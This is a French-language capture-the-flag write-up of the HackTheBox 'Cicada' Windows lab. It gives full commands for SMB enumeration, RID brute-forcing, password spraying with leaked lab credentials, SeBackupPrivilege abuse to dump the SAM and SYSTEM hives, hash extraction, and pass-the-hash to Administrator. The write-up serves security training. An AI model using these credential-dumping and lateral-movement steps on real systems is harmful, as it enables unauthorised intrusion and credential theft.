---
description: >-
  Cicada HackTheBox Easy Windows machine writeup covering SMB enumeration (RID-Brute), information leakage (User Description) [netexec], privilege escalation (SeBackupPrivilege), and SAM Extraction [pypykatz], with practical commands, foothold analysis, and privilege escalation notes.
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Cicada HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/Cicada" %}

{% hint style="warning" %}
**Skills:**

* SMB Enumeration (RID-Brute)
* Information Leakage (User Description) \[netexec]
* Privilege Escalation (SeBackupPrivilege)
* SAM Extraction \[pypykatz]
* Pass-the-Hash \[EvilWinRM]
{% endhint %}

## Reconnaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/{B59317FF-FB85-4ABD-A72D-4C2AB2E295D2}.png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (797).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.11.35 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (798).png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard (53,88,135,139,389,445,464,593,636,3268,3269,5985,55169)

<figure><img src="../../../.gitbook/assets/image (799).png" alt=""><figcaption></figcaption></figure>

Scan de la version des ports avec Nmap:

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p53,88,135,139,389,445,464,593,636,3268,3269,5985,55169 10.10.11.35 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (800).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{74D491D3-7D9E-4B51-9747-DB1D4934D598}.png" alt=""><figcaption></figcaption></figure>

Pour résoudre les noms de domaine en adresses IP via DNS, on insère dans le fichier `/etc/hosts` le nom de domaine associé à son adresse IP:

<figure><img src="../../../.gitbook/assets/image (801).png" alt=""><figcaption></figcaption></figure>

### Port 445 - SMB

**Énumération SMB avec smbmap**

Pour lister les ressources partagées avec une session null :

```bash
smbmap -H 10.10.11.35 -u 'null'
```

<figure><img src="../../../.gitbook/assets/{32BBA777-A779-4827-BB71-A6B36E0CA98D}.png" alt=""><figcaption></figcaption></figure>

Le dossier **HR** contient un fichier texte intéressant. Nous explorons son contenu :

```bash
smbmap -H 10.10.11.35 -u 'null' -r HR
```

<figure><img src="../../../.gitbook/assets/image (802).png" alt=""><figcaption></figcaption></figure>

**Téléchargement du fichier**

Nous accédons au partage et téléchargeons le fichier :

```bash
smbclient //10.10.11.35/HR -N
get "Notice from HR.txt"
```

<figure><img src="../../../.gitbook/assets/image (803).png" alt=""><figcaption></figcaption></figure>

Le fichier contient un mot de passe

* password: `Cicada$M6Corpb*@Lp#nZp!8`

<figure><img src="../../../.gitbook/assets/image (804).png" alt=""><figcaption></figcaption></figure>

## Énumération RID-Brute

#### Pour identifier les utilisateurs du domaine, nous lançons une attaque RID-Brute :

```bash
crackmapexec smb 10.10.11.35 -u 'Guest' -p "" --rid-brute
```

> Le paramètre `--rid-brute` est utilisé pour effectuer une **attaque par force brute** sur les **RID (Relative Identifiers)** des utilisateurs dans un domaine Windows. Un RID est une partie de l'identifiant unique d'un utilisateur dans un système Windows et est généralement utilisé pour identifier les comptes utilisateurs et les groupes

<figure><img src="../../../.gitbook/assets/{2A5D72BB-3931-490A-A31B-C3A9D1B42C52}.png" alt=""><figcaption></figcaption></figure>

Voici la liste des utilisateurs trouvés :

```
Administrator
Guest
krbtgt
CICADA-DC$
john.smoulder
sarah.dantelia
michael.wrightson
david.orelious
emily.oscars
```

#### Validation des utilisateurs

Nous testons le mot de passe trouvé pour tous les utilisateurs :

```bash
crackmapexec smb 10.10.11.35 -u users.txt -p 'Cicada$M6Corpb*@Lp#nZp!8'
```

L'utilisateur **michael.wrightson** utilise ce mot de passe.

<figure><img src="../../../.gitbook/assets/image (807).png" alt=""><figcaption></figcaption></figure>

### User Michael:

### Énumération avec netexec

Nous utilisons les crédentials de **michael.wrightson** pour explorer davantage :

```bash
netexec smb 10.10.11.35 -u 'michael.wrightson' -p 'Cicada$M6Corpb*@Lp#nZp!8' --users
```

<figure><img src="../../../.gitbook/assets/{B3D3F99E-A22B-4BC1-8C00-C79341B106DC}.png" alt=""><figcaption></figcaption></figure>

Cela révèle le mot de passe en clair de l’utilisateur **david.orelious** :

* username: `david.orelious`
* password: `aRt$Lp#7t*VQ!3`

**Validation et énumération SMB avec les identifiants de&#x20;**_**david.orelious**_

### Pivoting User David

Nous validons les identifiants de _david.orelious_ avec _CrackMapExec_ :

```bash
crackmapexec smb 10.10.11.35 -u 'david.orelious' -p 'aRt$Lp#7t*VQ!3'
```

<figure><img src="../../../.gitbook/assets/image (808).png" alt=""><figcaption></figcaption></figure>

Ensuite, nous explorons les partages SMB accessibles sur la cible avec _smbmap_ :

```bash
smbmap -H 10.10.11.35 -u david.orelious
```

<figure><img src="../../../.gitbook/assets/image (809).png" alt=""><figcaption></figcaption></figure>

Nous nous connectons ensuite au partage _DEV_ avec _smbclient_ :

```bash
smbclient //10.10.11.35/DEV -U david.orelious
```

Dans ce partage, nous trouvons un script nommé _backup\_script.ps1_.

<figure><img src="../../../.gitbook/assets/{DD71513F-0CE1-4AC7-BC20-E1974106A32A}.png" alt=""><figcaption></figcaption></figure>

### Pivoting User Emily

Nous téléchargeons le script _backup\_script.ps1_ avec la commande _get_ et découvrons les identifiants de l'utilisateur _emily.oscars_

* username: emily.oscars
* password: Q!3@Lp#M6b\*7t\*Vt

<figure><img src="../../../.gitbook/assets/image (810).png" alt=""><figcaption></figcaption></figure>

Nous validons ces identifiants avec _CrackMapExec_ :

```bash
crackmapexec smb 10.10.11.35 -u 'emily.oscars' -p 'Q!3@Lp#M6b*7t*Vt'
```

Puis, nous nous connectons à la machine avec _Evil-WinRM_ :

```bash
evil-winrm -i 10.10.11.35 -u 'emily.oscars' -p 'Q!3@Lp#M6b*7t*Vt'
```

<figure><img src="../../../.gitbook/assets/image (811).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt

Nous récupérons le flag dans le fichier _user.txt_.

<figure><img src="../../../.gitbook/assets/image (812).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation

### whoami /priv - SeBackupPrivilege

{% embed url="https://starlox.medium.com/windows-privesc-with-sebackupprivilege-enable-b9e949219caf" %}

**Vérification des privilèges**

Pour commencer, vérifions les privilèges de l'utilisateur actuel. Exécutez la commande suivante pour vérifier si l'utilisateur dispose du privilège `SeBackupPrivilege` :

```bash
whoami /priv
```

<figure><img src="../../../.gitbook/assets/image (2712).png" alt=""><figcaption></figcaption></figure>

**Téléchargement des fichiers DLL nécessaires**

Pour abuser de ces privilèges, nous devons télécharger des fichiers DLL sur la machine de la victime. Vous pouvez l'obtenir [**ici**](https://github.com/giuliano108/SeBackupPrivilege) .

1. **SeBackupPrivilegeCmdLets.dll**

{% embed url="https://github.com/giuliano108/SeBackupPrivilege/blob/master/SeBackupPrivilegeCmdLets/bin/Debug/SeBackupPrivilegeCmdLets.dll" %}

2. **SeBackupPrivilegeUtils.dll**

{% embed url="https://github.com/giuliano108/SeBackupPrivilege/blob/master/SeBackupPrivilegeCmdLets/bin/Debug/SeBackupPrivilegeUtils.dll" %}

Téléchargez ces fichiers sur la machine de la victime à l'aide des commandes suivantes

```powershell
upload SeBackupPrivilegeCmdLets.dll
upload SeBackupPrivilegeUtils.dll
```

<figure><img src="../../../.gitbook/assets/image (2713).png" alt=""><figcaption></figcaption></figure>

**Chargement des modules DLL**

Une fois les fichiers DLL téléchargés, chargez-les dans la session PowerShell en utilisant les commandes suivantes :

```powershell
Import-Module .\SeBackupPrivilegeCmdLets.dll
Import-Module .\SeBackupPrivilegeUtils.dll
```

**Sauvegarde des fichiers SAM et SYSTEM**

Nous allons maintenant sauvegarder les fichiers `SAM` et `SYSTEM` qui contiennent les informations d'identification de l'utilisateur. Utilisez les commandes suivantes pour les sauvegarder :

```powershell
reg save hklm\sam sam
reg save hklm\system system
```

<figure><img src="../../../.gitbook/assets/image (2715).png" alt=""><figcaption></figcaption></figure>

**Téléchargement des fichiers SAM et SYSTEM**

Après avoir sauvegardé les fichiers, vous pouvez les télécharger sur votre machine virtuelle (VM) pour les analyser :

```powershell
download sam
download system
```

<figure><img src="../../../.gitbook/assets/image (2716).png" alt=""><figcaption></figcaption></figure>

### **Extraction des hachages du fichier SAM**

Utilisez `samdump2` pour extraire les hachages des fichiers `SAM` et `SYSTEM` :

```bash
samdump2 system sam
```

<figure><img src="../../../.gitbook/assets/image (2718).png" alt=""><figcaption></figcaption></figure>

Si cette commande ne fonctionne pas, vous pouvez essayer avec `pypykatz` pour extraire les hachages directement :

```bash
pypykatz registry system --sam sam
```

<figure><img src="../../../.gitbook/assets/image (2717).png" alt=""><figcaption></figcaption></figure>

Cela devrait vous fournir un hachage valide, comme par exemple :

* hash: `2b87e7c93a3e8a0ea4a581937016f341`

### **Pass-the-Hash avec Evil-WinRM**

Maintenant que vous avez le hachage, vous pouvez l'utiliser pour effectuer un "Pass-the-Hash" et vous connecter à la machine cible en utilisant `evil-winrm` :

```bash
evil-winrm  -i 10.10.11.35 -u administrator -H 2b87e7c93a3e8a0ea4a581937016f341
```

<figure><img src="../../../.gitbook/assets/{97029CC7-1C0D-4857-984D-5B10A40D1DD8}.png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/{51FD37ED-70B8-4CB1-BF29-FF915302BBBE}.png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{4F7CCF65-DFFC-4675-AD9B-9373499A0D92}.png" alt=""><figcaption></figcaption></figure>
